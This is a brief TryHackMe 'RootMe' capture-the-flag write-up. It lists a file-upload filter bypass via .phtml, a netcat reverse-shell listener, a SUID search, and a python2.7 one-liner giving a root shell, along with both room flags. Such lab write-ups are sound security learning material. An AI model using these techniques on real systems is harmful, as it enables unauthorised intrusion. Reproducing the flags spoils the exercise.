# TryHackMe — RootMe Writeup

## Recon
- Nmap found SSH (22) and HTTP (80) open
- Gobuster found `/panel` (upload form) and `/uploads`

## Exploitation
- Upload filter blocked `.php`
- Bypassed with `.phtml` extension
- Reverse shell payload uploaded as `shell.phtml`
- Netcat listener (`nc -lvnp 4444`) caught shell as `www-data`

## User Flag
- `find / -name user.txt 2>/dev/null`
- `cat /var/www/user.txt`
- Flag: `THM{y0u_g0t_a_sh3ll}`

## Privilege Escalation
- `find / -perm -4000 -type f 2>/dev/null`
- Found SUID binary: `/usr/bin/python2.7`
- Exploited: `/usr/bin/python2.7 -c 'import os; os.execl("/bin/sh", "sh", "-p")'`
- Got root shell

## Root Flag
- `cat /root/root.txt`
- Flag: `THM{pr1v1l3g3_3sc4l4t10n}`
